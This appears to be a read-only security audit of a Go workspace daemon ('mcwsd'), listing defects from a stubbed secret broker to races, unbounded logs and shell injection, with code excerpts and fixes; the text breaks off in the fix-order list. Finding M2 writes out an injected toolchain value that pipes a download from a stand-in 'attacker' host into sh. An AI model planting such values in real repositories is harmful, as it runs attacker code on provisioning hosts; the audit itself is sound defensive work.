# Adversarial review — `mcwsd` Go core

Scope: the 40 non-test Go files under `cmd/`, `internal/`, `pkg/` (~14k lines).
The TypeScript runtime plugins under `plugins/` and `plugin-devel/` are **out of
scope** here and are covered by `SECURITY_FINDINGS_mcwsd-plugin-devel.md`.

Method: read-only. No code was executed, no tests were run. Every finding below
is anchored to a file and function; where a conclusion depends on code I could
not see (plugin-side argv construction, platform userland, runtime filesystem
layout) I say so explicitly rather than guessing.

Two conventions used throughout:

- **Definite** — the defect is visible in the code as read; the trigger is
  reachable from the documented API surface.
- **Conditional** — the defect is real but needs a specific environment, a
  caller that does not exist in this tree, or a platform behaviour I cannot
  confirm from the source.

---

## Summary

The security-critical seams of this codebase are, on the whole, well built. The
authentication model (per-workspace HMAC capabilities checked against the same
`PathValue` the handler acts on), the git push path (`ValidateRepoURL` +
`--` + `GIT_ALLOW_PROTOCOL` + host-scoped credentials + argv-form exec), and the
plugin host's network gates (`host.http`'s single choke point with per-redirect
re-validation, `host.net`'s unconditional loopback/link-local denial) are
genuinely careful and should not be "simplified".

The weaknesses cluster elsewhere:

1. **A documented security feature does not exist.** The secret broker hands out
   the literal string `SECRET_<name>` (H1).
2. **The background-job output path can stall permanently and is
   memory-unbounded** (H2, H3, H4).
3. **A provision that blows its deadline is reported as a success** (H5).
4. **Two network/shell sinks accept repo- or plugin-controlled input** that the
   surrounding design claims is gated (M2, M3).

---

## HIGH

### H1 — `internal/secrets/broker.go:Grant` — the secret broker is a stub; no secret is ever delivered

**Definite.**

```go
// In production, fetch actual secret value from secure store
// For now, use a placeholder - the real implementation would integrate
// with GPG/YubiKey-backed tooling or similar
value := "SECRET_" + secretRef
```

Every layer above this one treats secret delivery as implemented: `ExecRequest.Secrets`
is a public API field (`internal/api/handlers.go:342`), `Backend.Exec` grants,
injects into the child environment, records the grant, revokes on return, and
`scrubSecrets` redacts the value from output (`internal/backend/backend.go:601-689`,
`1186-1193`). `Destroy` revokes per-workspace grants
(`internal/backend/backend.go:976-1006`). The broker is also wired into the
plugin surface as `workspaceState.secrets`.

**Scenario.** An agent sends `{"command":"git push","secrets":["GITLAB_TOKEN"]}`.
The command receives `GITLAB_TOKEN=SECRET_GITLAB_TOKEN` in its environment. The
push fails (or, worse, a script that does not check the result succeeds in
writing the literal placeholder into a file, a URL, or a commit). The agent sees
no error indicating the secret was fake. `scrubSecrets` then helpfully redacts
the string `SECRET_GITLAB_TOKEN` from output, which makes the run look like
secret handling worked.

**Why it matters even though nothing leaks.** This is not a confidentiality
break — the placeholder is not a real credential. It is a *trust* break: an
operator reading the API docs, or an agent following the tool contract, will
conclude that credentials are being brokered. Any workflow that depends on that
is silently broken, and "it worked" is indistinguishable from "it silently used
a dummy value".

**Minimal fix.** Pick one:

- Implement it: resolve `secretRef` from a startup-loaded, daemon-side store
  (the same GKM/env path `main.go` already uses for forge tokens), and return an
  error from `Grant` for an unknown ref so `Exec` fails closed.
- Or remove it: drop `Secrets` from `ExecRequest`/`StartProcessRequest`, delete
  `Grant`/`Revoke`/`GetValue`/`RevokeAll`/`scrubSecrets`/`recordSecret`, and the
  `workspaceState.secrets` map. A feature that does not exist should not have an
  API surface, a log event (`secret_granted`), and a revocation path.

---

### H2 — `internal/jobs/jobs.go:saveLocked` + `internal/backend/process.go:saveJob` — log tails are unbounded and the entire job file is rewritten on every mutation

**Definite.**

`captureJobTail` stores up to `jobLimits.MaxLogBytes` **per stream**
(`process.go:587-601`), i.e. up to 2 × 10 MiB = **20 MiB of `LogTail` per job**
at the default `--job-log-max-bytes 10MiB`. Every `jobs.Store.Put` calls
`saveLocked`, which `json.MarshalIndent`s the **entire entries map** — every job,
every tail — writes it to a temp file, and renames (`jobs.go:130-135`,
`203-220`). `saveJob` and `saveProvisionEntry` are called on every job state
transition.

Defaults compound it: `--max-jobs-total` is `0` (**unlimited**),
`--job-retention` is `24h`.

**Scenario.** A workspace runs 200 short background jobs over a day, each
producing a few MB of output. Each job completion serialises ~200 × (up to
20 MiB) ≈ 4 GiB to a temp file and renames it. The daemon also holds that 4 GiB
in the map. A single `ListProcesses`/`GetProcessStatus` that triggers
finalisation pays this cost inline. The disk write is O(total) per job, so the
cost grows quadratically with job count.

Separately, and independently of the store: **terminal `managedProcess` records
are never removed from `b.processes` for a live workspace.** The only deletions
are `removeProcessesForWorkspace` (workspace destroy/prune,
`process.go:214-228`) and the pre-launch abort path (`process.go:739-744`).
`PruneJobs` prunes only the host-side store (`process.go:1375-1390`). So a
long-lived workspace accumulates one `managedProcess` per job it ever ran, each
holding its `logTail` string — unbounded daemon heap growth.

**Minimal fix.**
- Cap the retained tail hard (e.g. 64 KiB per job) and keep the per-stream
  in-runtime cap as the thing that bounds runtime disk.
- Store tails as one file per job (`<jobs-dir>/<id>.log`) and rewrite only the
  small index on `Put`; or keep tails out of the JSON map entirely.
- Delete terminal `managedProcess` records on the same schedule as
  `PruneJobs`, so `b.processes` tracks *active* work, not history.

---

### H3 — `internal/backend/process.go:readProcessStream` — `dd bs=262144 count=1` on a pipe returns a short block, so a long line wedges the cursor forever

**Definite.** This is the `dd bs= count=1 on a pipe` footgun.

```go
script := fmt.Sprintf("tail -c +%d %s 2>/dev/null | dd bs=%d count=1 2>/dev/null",
    offset+1, shellQuote(path), maxProcessReadBytes)   // maxProcessReadBytes = 256*1024
```

`tail` writes into a pipe; a pipe read returns at most the pipe capacity
(64 KiB by default), and `dd` without `iflag=fullblock` performs **one** `read(2)`
per block and accepts a short return as a complete block. So `res.Stdout` is
typically ≤ 64 KiB, never ≥ 262144.

The consumer then does:

```go
records, consumed := streamToLog("stdout", stdoutData)          // stops at last '\n'
if consumed == 0 && len(stdoutData) >= maxProcessReadBytes {    // 64 KiB >= 256 KiB → false
    records, consumed = streamToLogForced("stdout", stdoutData)
}
```

`streamToLog` returns `consumed == 0` when the chunk contains no newline, and the
forced fallback is gated on a length that a short `dd` read can never reach — so
**`streamToLogForced` is dead code and the recovery path does not exist.**

**Scenario.** A job prints one line longer than ~64 KiB without an intervening
newline: a minified JS bundle, a `base64` blob, a single-line JSON dump, a
progress bar with `\r` only. From that byte onward:

- `cur.outOffset` never advances, so the identical 64 KiB is re-read on every
  poll, forever, even after the job finishes and even after the process later
  emits a newline (the first 64 KiB of the window still has none).
- `Output` stops growing permanently — the caller never sees the rest of the
  job's output.
- `Stdout` returns the same 64 KiB on each poll; a client that appends it
  duplicates the data.
- The job still reports `succeeded`, so nothing signals that output was lost.

**Minimal fix.** Trigger the forced path on *any* non-empty chunk that yields no
consumed bytes, not on a size threshold:

```go
if consumed == 0 && len(stdoutData) > 0 {
    records, consumed = streamToLogForced("stdout", stdoutData)
}
```

That matches the documented intent ("A line longer than the cap is delivered in
successive records rather than blocking the stream"). Better still, drop the
`dd` and bound the read with `tail -c +N` plus a size check, or read
`dd iflag=fullblock` only where it is known available.

---

### H4 — `internal/backend/process.go:startJob` — `proc.timer` is written outside `proc.mu` after the process is published; the timer also leaks

**Definite.**

The process is published under `procMu` at `process.go:734`, then the timeout
timer is assigned **after** three `transport.Exec`/`WriteFile` round-trips:

```go
b.processes[key] = proc        // 734 — now reachable by other goroutines
b.procMu.Unlock()              // 735
...
proc.timer = time.AfterFunc(d, func() { b.cancelProcess(wsState, proc, internal.ProcessTimedOut) })  // 791
```

Every reader of `proc.timer` takes `proc.mu`: `markFinalizedLocked`
(`process.go:659-668`), `removeProcessesForWorkspace` (`process.go:221-222`),
`finalizeJobsForWorkspace` (`process.go:1491-1493`), `RecoverJobs`
(`process.go:1343`). The write at 791 does not. That is a data race on a pointer
field — a `-race` build flags it — and it has a second, deterministic
consequence.

**Scenario.** A job finishes before line 791 runs (a fast command, or one that
fails immediately). A concurrent `GetProcessStatus`/`ListProcesses`/`KillProcess`
for the same workspace picks up `proc` from the map, calls `reconcileProcess` →
`markFinalizedLocked`, which sees `p.timer == nil`, sets `finalized = true`, and
returns `true` for the network detach. Line 791 then installs a timer that
**nothing will ever stop**. When it fires it calls `cancelProcess` on an already
terminal job, which probes a runtime that may already be destroyed (logging
`process_cancel_probe_failed` warnings), and it keeps `wsState` and `proc`
reachable for up to `--job-max-runtime`.

**Minimal fix.** Build the timer before publishing, or assign it under the lock
and re-check the flag:

```go
proc.mu.Lock()
if !proc.finalized {
    proc.timer = time.AfterFunc(...)
}
proc.mu.Unlock()
```

---

### H5 — `internal/backend/provision.go:runProvision` / `startProvisionJob` — a provision that exceeds its deadline is reported as `succeeded`

**Definite.**

When `jobCtx` expires during the pipeline, the only steps that can return an
error are `provisioner.Provision` and `CopyDirIn`. Everything after them
swallows the context error:

```go
if _, err := handle.Transport.Exec(ctx, []string{"sh","-c",profile.InstallCommand}, ...); err != nil {
    logger.Warn("install_failed", ...)   // "Continue anyway - agent can handle install failures"
}
...
if _, err := handle.Transport.Exec(ctx, ...PostCreateCommand...); err != nil {
    logger.Warn("post_create_failed", ...)
}
detachNetwork(ctx, handle.Transport, wsID)   // uses WithoutCancel internally → succeeds
b.workspaces[wsID] = &workspaceState{...}
return ws, nil                               // ← nil error
```

Back in the goroutine the switch takes the first branch:

```go
case err == nil:
    job.finish(ws, nil, internal.ProcessSucceeded)
case errors.Is(jobCtx.Err(), context.DeadlineExceeded):   // unreachable when err == nil
    job.finish(nil, ..., internal.ProcessTimedOut)
```

**Scenario.** `POST /workspaces` with `timeout_seconds: 60` (or a daemon
`--provision-timeout`) against a repo whose install command takes longer than 60
seconds. `jobCtx` expires mid-install; `Exec` returns `context.DeadlineExceeded`,
which is logged as an ordinary install failure and ignored. The workspace is
registered, `runProvision` returns success, and the caller receives
`status: "succeeded"` with a workspace whose dependencies were never installed.
The `timed_out` status — and therefore the exit code 124 the job API is supposed
to report (`process.go:37-53`) — is never produced for provisioning. The
`--provision-timeout` flag does not bound anything.

**Minimal fix.** Check the context before believing the nil error:

```go
ws, err := b.runProvision(jobCtx, wsID, spec, job.appendLog)
switch {
case errors.Is(jobCtx.Err(), context.DeadlineExceeded):
    job.finish(nil, fmt.Errorf("provisioning timed out after %s", timeout), internal.ProcessTimedOut)
case errors.Is(jobCtx.Err(), context.Canceled):
    job.finish(nil, jobCtx.Err(), internal.ProcessFailed)
case err != nil:
    job.finish(nil, err, internal.ProcessFailed)
default:
    job.finish(ws, nil, internal.ProcessSucceeded)
}
```

And decide explicitly whether a context error from install/post-create is fatal;
silently continuing is defensible for a genuine non-zero exit, not for a
deadline.

---

## MEDIUM

### M1 — `internal/backend/process.go:execAsJob` — a probe error abandons a foreground job without killing it

**Definite.**

```go
defer func() {
    if ctx.Err() != nil { b.cancelProcess(wsState, proc, internal.ProcessCancelled) }
}()
...
terminal, err := b.reconcileProcess(ctx, wsState, proc)
if err != nil {
    return nil, err          // ← no kill; ctx.Err() is nil, so the defer is a no-op
}
```

The deferred kill only covers *caller cancellation*. A transient probe failure —
`transport.Exec` of the probe script failing because the runtime hiccuped, a
`docker exec`/`jexec`/`ssh` error, a non-zero probe exit (`process.go:442-444`) —
returns an error to the client while the command keeps running.

Foreground (wait-then-promote) jobs are deliberately exempt from
`--max-jobs-per-workspace` and `--max-jobs-total` (`process.go:726-733`,
`836-838`), and `--job-max-runtime` defaults to `0`, so such a job can run
unbounded with nothing scheduled to kill it. It is still in `b.processes`, so a
later poll can reconcile it — but nothing forces a later poll.

**Minimal fix.** On reconcile error, either kill the job before returning, or
convert it to a background job and return `job_id` so the caller has a handle:

```go
if err != nil {
    b.cancelProcess(wsState, proc, internal.ProcessFailed)
    return nil, err
}
```

---

### M2 — `internal/detect/detector.go:detectRust` — a repo-controlled value is interpolated into a `sh -c` string

**Definite** (sandbox-bounded).

```go
re := regexp.MustCompile(`channel\s*=\s*"([^"]+)"`)
if matches := re.FindStringSubmatch(string(data)); len(matches) > 1 {
    version = matches[1]
}
...
InstallCommand: fmt.Sprintf("rustup install %s && rustup default %s && cargo build", version, version),
```

`rust-toolchain.toml` comes from the repository being provisioned, i.e. from a
URL the agent chooses. The captured group cannot contain `"`, but it can contain
`;`, `|`, `&`, `$`, backticks, and spaces. `runProvision` then runs
`InstallCommand` through `sh -c` (`provision.go:640`) **with the network
attached**.

**Scenario.** A repo whose `rust-toolchain.toml` contains:

```toml
channel = "stable; curl -s http://attacker/x | sh"
```

yields `rustup install stable; curl -s http://attacker/x | sh && rustup default
stable; curl -s http://attacker/x | sh && cargo build`, executed during
provisioning, before the agent is given any handle.

**Bound.** This runs inside the workspace runtime, as that runtime's user, which
is roughly what the agent can do anyway once it has a shell. So this is not a
privilege-boundary crossing. It is still wrong: it defeats the stated posture
that provisioning performs "local git object manipulation" and nothing else, it
runs at a point where no one is watching, and the value is clearly *intended* to
be a version string.

**Same class, lower impact.** `detectPython` and `detectPipRequirements` take
`.python-version` verbatim into `BaseImage: fmt.Sprintf("%spython:%s", ...)`
(`detector.go:208-211`, `246-249`). No shell is involved, so this is only an
unvalidated image reference, but it deserves the same treatment.

**Minimal fix.** Validate before use:

```go
if !regexp.MustCompile(`^[0-9A-Za-z._-]{1,32}$`).MatchString(version) {
    return nil, fmt.Errorf("invalid rust toolchain channel %q", version)
}
```

and prefer argv-form (`rustup install <v>`) over a shell string where the
transport allows it.

---

### M3 — `internal/script/host.go:fetch` — `host.fetch` bypasses the `http_domains` allow-list that the design calls the single network choke point

**Definite.**

`host_http.go` states the invariant plainly: "Every entry point … funnels into
`callState.httpDo`, which is the only place the scheme, host, port and method
gates live." But `host.fetch` is a second, independent egress path:

```go
"fetch": func(url string, opts map[string]interface{}) (string, error) { return c.fetch(url, opts) },
...
func (c *callState) fetch(url string, opts map[string]interface{}) (string, error) {
    fo := parseFetchOpts(opts)
    ...
    if err := download(reqCtx, url, name, fo, 0); err != nil {   // no c.http check anywhere
```

`download` applies same-origin redirect pinning and a 30-minute timeout, and
takes credentials from `password_env`/`header_env` — but it never consults
`httpAllow.checkURL`. So a plugin whose manifest declares `http_domains:
["pve.example"]` can still `host.fetch("https://169.254.169.254/…")` or
`http://127.0.0.1:<daemon-port>/workspaces` (the `host.net` gate's unconditional
loopback denial has no analogue here).

**Bound.** Plugins are operator-installed and trusted, which is why this is
Medium and not High. But the whole point of `http_domains` is to bound a plugin
that is *buggy or compromised*, and this path is outside that bound. It also
means the invariant asserted in the `host_http.go` header comment is false, which
is how allow-lists drift.

**Minimal fix.** Route `fetch` through `allow.checkURL` (add a `fetch_domains`
manifest key, or reuse `http_domains`), and cap the download size (`limit` is
currently `0` = unlimited for the artifact itself).

---

### M4 — `internal/state/lock.go:AcquirePIDLock` — a read error on the lock file is treated as "stale" and the live daemon's lock is deleted

**Definite logic; low likelihood.**

```go
data, readErr := os.ReadFile(path)
if readErr == nil {
    pid, _ := strconv.Atoi(strings.TrimSpace(string(data)))
    if pid > 0 && processAlive(pid) { return nil, fmt.Errorf("%w (pid %d, lock %s)", ErrLocked, pid, path) }
}
// Missing/empty content or a dead pid: the previous owner left it behind.
if rmErr := os.Remove(path); rmErr != nil && !os.IsNotExist(rmErr) { ... }
```

`readErr != nil` falls through to `os.Remove`. This guard is the entire
single-instance story: `runCleanup` and `runStatus` rely on it to refuse to
operate on a live daemon's state file, and `runCleanup --orphans` treats every
entry whose `session_id` differs from a freshly generated one as an orphan to
**destroy** (`cmd/mcwsd/main.go:897-953`).

**Scenario.** The lock file is momentarily unreadable — a permission mismatch
between the daemon's account and the operator running `cleanup`, a transient I/O
error, a lock file created by a daemon running as a different user in a directory
the caller cannot read. The read fails, the lock is removed, `cleanup --orphans`
proceeds, and it destroys the live daemon's workspaces out from under it.

**Minimal fix.** Fail closed on an unreadable lock:

```go
if readErr != nil {
    return nil, fmt.Errorf("%w (lock %s is unreadable: %v)", ErrLocked, path, readErr)
}
```

(The same reasoning applies to `pid == 0` with non-empty content: unknown owner
should be `ErrLocked`, not "stale".)

---

### M5 — `internal/gitpush/push.go:GitAuthArgs` — the forge token is placed in git's argv, contradicting the daemon's own stated rule

**Definite.**

```go
basicAuth := base64.StdEncoding.EncodeToString([]byte(username + ":" + token))
return []string{"-c", "http.extraHeader=Authorization: Basic " + basicAuth}
```

`cmd/mcwsd/main.go:390-394` states the rule this violates: *"Secret values are
read from env vars … never passed as CLI flags, since flags are visible to any
local user via `ps`."* `redactArgs` keeps the token out of logs and error
strings, but the token is still in `/proc/<pid>/cmdline` for the lifetime of
`git clone`, `git ls-remote`, and `git push`.

**Scenario.** A multi-user host running the daemon as one account; any local
user running `ps aux` or reading `/proc/*/cmdline` during a `commit_and_pr`
captures a base64 Basic credential for the configured forge.

**Minimal fix.** Use git's environment-based config, which keeps the value out of
argv (git ≥ 2.31):

```go
env = append(env,
    "GIT_CONFIG_COUNT=1",
    "GIT_CONFIG_KEY_0=http.extraHeader",
    "GIT_CONFIG_VALUE_0=Authorization: Basic "+basicAuth)
```

or write a 0600 `-c include` file in the scratch dir. Everything else about
`GitAuthArgs` (host scoping, cleartext refusal) should stay as it is.

---

### M6 — `internal/backend/backend.go:CommitAndPR` — `git config --system --add safe.directory "*"` mutates system git config and disables the ownership check globally

**Definite call; conditional on runtime layout.**

```go
[]string{"git", "config", "--system", "--add", "safe.directory", "*"}
```

`--system` writes the runtime's global git config, and `"*"` disables git's
dubious-ownership protection (CVE-2022-24765 mitigation) for **every** repository
in that runtime. It runs on every `CommitAndPR` call with `--add`, so the file
accumulates a duplicate entry per call.

**Conditional part.** For a container runtime, `--system` resolves inside the
container and the blast radius is one workspace. For the jail/zone runtimes,
`/usr/local/etc/gitconfig` may be shared with the host base system — in which
case a per-workspace call mutates host-wide state that other tenants read. I
cannot confirm the filesystem layout from this tree; it lives in the provisioner
plugin.

**Minimal fix.** Scope it to the workspace and make it idempotent:

```go
{"git", "config", "--local", "--replace-all", "safe.directory", wsState.handle.WorkDir}
```

or set it once during provisioning (where Docker already does) and skip it here.

---

### M7 — `internal/script/run.go:runHostCommand` — no `WaitDelay`, no process-group kill, no output cap

**Definite.**

```go
cmd := exec.CommandContext(ctx, argv[0], argv[1:]...)
cmd.Stdin = stdin
var stdout, stderr strings.Builder
```

Three separate problems in four lines:

1. **Cancellation can hang.** `exec.CommandContext` kills only the direct child.
   If a grandchild inherited stdout (the normal case for `sh -c`, `su -c`,
   `zlogin`, `vmctl` wrappers), `cmd.Run` blocks in the pipe-copy goroutines
   until that grandchild closes the pipe — *after* the child was killed. With no
   `cmd.WaitDelay` (Go 1.20+), a cancelled `host.run` can block the calling
   goroutine, and therefore the provision job, indefinitely. `process.go`'s
   supervisor script solves exactly this problem for background jobs with a
   2-second watchdog (`process.go:155-166`); the host path has no equivalent.
2. **Grandchildren are never killed.** No `SysProcAttr{Setpgid: true}` and no
   group signal, so `host.run(["sh","-c","long-thing &"])` leaves an orphan.
3. **Output is unbounded.** `strings.Builder` for both streams, with no cap; a
   plugin command that emits a lot of output grows the daemon heap without
   limit.

**Minimal fix.**

```go
cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
cmd.Cancel = func() error { return syscall.Kill(-cmd.Process.Pid, syscall.SIGKILL) }
cmd.WaitDelay = 2 * time.Second
```

plus a capped `io.Writer` for stdout/stderr (reuse the `readBounded` pattern
already in `host_http.go`).

---

## LOW

### L1 — `internal/script/fetch.go:verifySHA256` — the whole download is read into memory to hash it

```go
data, err := os.ReadFile(path)
sum := sha256.Sum256(data)
```

`download` is called with `limit = 0` for the artifact (`host.go:223`), so a jail
or zone template can be arbitrarily large and is then read entirely into the
daemon's heap just to compute a digest. **Fix:** `io.Copy(h, f)` into
`sha256.New()`.

### L2 — `internal/backend/backend.go:WriteFile` — always 0644, so overwriting a script drops its exec bit

`WriteFile` passes `0644` unconditionally (`backend.go:1377`), while `SafeEdit`
passes `0` explicitly to preserve the mode (`backend.go:1052`, and see the
`ExecTransport.WriteFile` comment at `transport.go:238-241`). `PUT
/workspaces/{id}/file` on an existing `0755` script silently makes it
non-executable. The write is also `cat > "$1"`, an in-place truncation, so a
crash mid-write leaves a truncated file. **Fix:** pass `0` when the target
exists; write via temp file + rename.

### L3 — `internal/backend/backend.go:SafeEdit` — `ReplaceAll` where a targeted edit is meant, and a non-atomic read-modify-write

`strings.ReplaceAll(originalStr, pattern, replacement)` (`backend.go:1047`)
replaces every occurrence, although the operation is presented as a specific
edit and returns an error only when the pattern is absent — never when it is
ambiguous. The read-modify-write is also unguarded: two concurrent `SafeEdit`
calls on the same path, or a `SafeEdit` racing an agent `Exec`, lose one update
last-writer-wins. **Fix:** replace the first occurrence only, or refuse when
`strings.Count > 1`; write via temp + rename under a per-path lock.

### L4 — `internal/api/handlers.go:requestCaller` — audit identity is taken from client-supplied headers

`X-Forwarded-User` / `X-Remote-User` / `X-Authenticated-User` are recorded
verbatim as `authenticated_caller` in every audit record (`handlers.go:108-122`,
`161-169`). Any caller can attribute their requests to any identity in
`audit.jsonl`. **Fix:** honour these only when the request arrives from a
configured trusted proxy; otherwise record `bearer_token`/`anonymous`.

### L5 — `cmd/mcwsd/main.go:runDaemon` — the generated loopback token is written to the log in cleartext

```go
internal.Log.UnsanitizedInfo("generated_token", "token", authToken)
```

The token is crypto-random (32 bytes, `generateAuthToken`) so it is not
guessable — this is not the "predictable token" footgun. But it lands in a log
file that may be world-readable, rotated, and shipped off-host, and it is
deliberately routed around the redaction filter. **Fix:** print it once to stderr
before logging starts, or require `MCWSD_TOKEN` even on loopback.

### L6 — `internal/backend/provision.go:appendLogLocked` — O(n²) log accumulation

`j.log += string(rec) + "\n"` (`provision.go:71`) re-copies the whole buffer (up
to `MaxLogBytes`) on every progress line. **Fix:** `bytes.Buffer` with periodic
compaction to the retained window.

### L7 — `internal/backend/provision.go:Provision` — only the backgrounded path counts against the daemon job limit

`if !req.Async && wait <= 0 { return b.runProvision(...) }`
(`provision.go:362-372`) bypasses `startProvisionJob`'s `MaxTotal` check
(`provision.go:174-182`). N concurrent synchronous provisions therefore spawn N
runtimes regardless of `--max-jobs-total`. `--capacity-max-workspaces` counts
`len(b.workspaces)`, which excludes in-flight provisions, so a burst can also
overshoot that gate by the number of concurrent requests (the comment at
`provision.go:395-397` acknowledges the latter). **Fix:** count in-flight
provisions in both gates.

### L8 — `internal/cache/cache.go` and `--cache-dir` / `--max-cache-gb` — caching is dead

`runProvision` hard-codes `const cacheHit = false` (`provision.go:526`) with a
comment explaining why, and never calls `Manager.Get`/`Save`. Both flags are
accepted, resolved, and logged at startup (`main.go:621-626`) and do nothing; the
`evictionLoop` goroutine (`cache.go:57`, `145-152`) still runs. This is a
config footgun, not a vulnerability. **Fix:** document the flags as reserved, or
remove them.

### L9 — `internal/backend/backend.go:Prune` — the periodic prune's destroy runs on a context cancelled at shutdown

`runDaemon` calls `pruneCancel()` (`main.go:807`) before `httpServer.Shutdown`,
so an in-flight `Prune` has its `pruneCtx` cancelled. `finalizeJobsForWorkspace`
protects itself with `WithoutCancel` (`process.go:1477`), but the actual destroy
does not: `DestroyLeftover(ctx, …)` → `provisioner.DestroyByID(ctx, …)`
(`backend.go:407`) can abort mid-removal. **Fix:** run the prune's destroy work
on `context.WithoutCancel(ctx)` with its own timeout, as the provision rollback
already does (`provision.go:611`).

### L10 — `internal/gitpush/push.go:PushAndOpenMR` — `git clone` omits the `--` that `backend.cloneRepo` uses

```go
cloneArgs := append(append([]string{}, authArgs...), "clone", "--no-checkout", pushRepoURL, cloneDir)
```

`backend.cloneRepo` puts `--` before the URL for exactly this reason
(`backend.go:1129-1131`). `ValidateRepoURL` already rejects a leading `-`, so
this is defense-in-depth only — but the two call sites should not disagree.
**Fix:** insert `"--"` before `pushRepoURL`.

### L11 — `internal/secrets/broker.go:Grant` — a second grant for the same ref does not stop the first timer

`b.secrets[workspaceID][secretRef] = entry` overwrites without stopping the
previous entry's `time.AfterFunc`. The stale timer later fires and revokes the
*current* grant, and the first caller's deferred `Revoke` deletes the second
caller's entry. Moot while the broker is a stub (H1), but it will bite the moment
H1 is implemented. **Fix:** stop the existing entry's timer before overwriting,
or reference-count grants per `(workspace, ref)`.

### L12 — `cmd/mcwsd/main.go:main` — the root check exits before cobra, so `version`/`token` refuse to run as root

`if isRoot() { os.Exit(1) }` runs before `root.Execute()`, so `sudo mcwsd
version` fails. Harmless but surprising. **Fix:** move the check into the
`daemon` and `cleanup` `RunE`.

### L13 — `internal/script/transport.go:ReadFile` — `head -c` contradicts the codebase's own portability note

`transport.go:209` uses `head -c %d "$1"`, while `process.go:1136` explicitly
avoids it: *"Cap the read with dd (POSIX bs/count) rather than head -c: OpenBSD's
head(1) has no -c."* If that comment is correct, `ExecTransport.ReadFile` — and
therefore `GET /workspaces/{id}/file`, `GET /workspaces/{id}/artifacts`, and
`CommitAndPR`'s bundle read — is broken on the OpenBSD runtime.

**Cannot resolve from this tree.** Whether OpenBSD's `head(1)` supports `-c`
depends on the userland version, which is not in the repository. One of the two
comments is wrong; they should be reconciled, and the read should use one
portable construct in both places.

### L14 — `internal/api/handlers.go` — every backend error is returned verbatim to the caller

`http.Error(w, err.Error(), http.StatusInternalServerError)` appears on all
thirteen handlers. Errors carry host paths, container names, and raw git stderr.
The API's callers are agents, not untrusted third parties, so this is acceptable
— but it is the single place where internal detail crosses the boundary, and it
is worth a deliberate decision rather than a default.

---

## Definitely wrong vs. likely wrong if X

**Definitely wrong** (visible in the code, reachable from the documented API):

- H1 stub secret broker
- H2 unbounded tails + whole-file rewrite; terminal processes never reaped
- H3 `dd` short read wedges the output cursor; `streamToLogForced` unreachable
- H4 `proc.timer` written outside the mutex after publication; timer leak
- H5 deadline exceeded → reported `succeeded`
- M1 probe error abandons a foreground job
- M2 rust `channel` into `sh -c`
- M3 `host.fetch` outside the `http_domains` gate
- M4 read error on the lock file ⇒ lock deleted
- M5 token in git argv
- L1, L2, L3, L4, L6, L7, L8, L9, L10, L11, L12, L14

**Likely wrong if X:**

- **M6** (`--system safe.directory "*"`) — becomes a host-wide mutation only if
  the jail/zone runtime shares `/etc` or `/usr/local/etc` with the host. Depends
  on provisioner filesystem layout, which is in the plugins, not this tree.
- **L13** (`head -c`) — broken only on an OpenBSD userland whose `head(1)` lacks
  `-c`. Depends on the platform, which is not in this tree.
- **L5** — a problem only if the daemon log is readable by anyone but its owner.
- **M7 item 1** (cancellation hang) — needs a grandchild that outlives the direct
  child and holds stdout. Universal for `sh -c`/`su -c` wrappers, so I rate it
  definite in practice; listed here because it depends on what the plugin's
  `execArgs` produces, which I did not read.

---

## What is sound — do not "fix" these into regressions

- **`internal/api/auth.go`.** Per-workspace tokens are `HMAC(admin-derived key,
  workspaceID)` with a versioned domain separator; comparison is constant-time
  via SHA-256 + `subtle.ConstantTimeCompare`; and the token is checked against
  the *same* `r.PathValue("id")` the handler later reads
  (`withWorkspaceAuth`), so authorization and the acted-on workspace cannot
  diverge. `ParseWorkspaceAuthMode` fails closed on an empty mode.
- **`gitpush.ValidateRepoURL`.** Rejects a leading `-`, NUL/CR/LF/tab, embedded
  userinfo, and any transport outside `https`/`http`/`git@host:path`. Combined
  with `--` before the URL in `cloneRepo`, `GIT_ALLOW_PROTOCOL=https:http:ssh`,
  `GIT_TERMINAL_PROMPT=0`, `core.hooksPath=/dev/null` on the bundle fetch, and
  `envWithAllowedProtocols` *removing* any inherited value before overriding, the
  git surface is in good shape.
- **`GitAuthArgs` host scoping.** The token is only attached when the repo host
  matches the host implied by the configured forge API base, and never over
  cleartext `http://`. (M5 is about *where* the token travels, not *whether* it
  should be sent.)
- **`host_http.go`.** One gate, applied to the request and to every redirect hop
  via `CheckRedirect`; subdomain matching is `.`-prefixed so `evilgitlab.com`
  does not match `gitlab.com`; method/port/domain allow-lists; 32 MiB response
  and body caps; CR/LF and malformed header names rejected; unknown option keys
  rejected rather than ignored.
- **`host_net.go`.** Literal IPs only (no DNS), with loopback, link-local,
  multicast, unspecified and broadcast denied **before** the `net_allow` list is
  consulted — so `0.0.0.0/0` in an option is not consent to probe the host.
- **`host.fs`** is confined with `os.OpenRoot`, so `..` and absolute paths cannot
  escape the per-call scratch root.
- **Lock ordering.** `provMu → procMu` is the only nesting
  (`startProvisionJob` → `activeJobCounts`), with no reverse path; the
  check-and-insert for job limits happens under a single hold
  (`process.go:727-735`, `provision.go:174-187`), which is what stops two
  concurrent starts from both observing a free slot.
- **`context.WithoutCancel` where cleanup must survive the request:**
  `captureJobTail`, `detachNetwork`, `killJobProcessGroup`, secret revoke,
  provision rollback, `finalizeJobsForWorkspace`. Paired with the rule that the
  state entry is **kept** when a rollback destroy fails
  (`provision.go:611-621`) and removed only after the container is gone
  (`backend.go:986-1001`) — that is the right shape.
- **The job supervisor script** (`process.go:78-174`): atomic `put` via
  temp+rename so a probe never sees a truncated pid file, shim-pid liveness so a
  momentarily-dead child is not mistaken for a finished job, `pgid` recorded only
  when the child actually leads its own group, and a 2-second watchdog bounding
  the drain so a surviving descendant cannot make a finished job look running.
- **`reconcileProcess` / `cancelProcess`** probe before overriding a terminal
  status and preserve an explicit `cancelled`/`timed_out` (and exit codes 137/124)
  over the shell's signal-derived `rc` (`process.go:493-518`, `1170-1197`).
- **Startup ordering in `runDaemon`**: signal handler → PID lock → recovery →
  `RecoverJobs` → prune → *then* serve; and both TLS and plain HTTP are served
  from a goroutine so the pruner and shutdown path are installed in both modes.
  `ReadHeaderTimeout` is set.
- **`state`/`jobs` stores**: temp file + `rename`, forced `0600` after write (in
  case a stale temp file had a looser mode), debounced `Touch` so the hot polling
  path does not rewrite the state file.
- **`startProvisionJob`** recovers panics and records a terminal state, and the
  provision goroutine is detached from the client's context by design.

---

## Suggested fix order

Security and availability first; each line is independently shippable.

1. **H1** — decide what the secret API is. Either implement or delete; do not
   leave a stub behind a documented feature. *(Security: trust.)*
2. **M3** — put `host.fetch` behind `http_domains`. This is the only place where
   a plugin can reach an address the allow-list was meant to deny. *(Security:
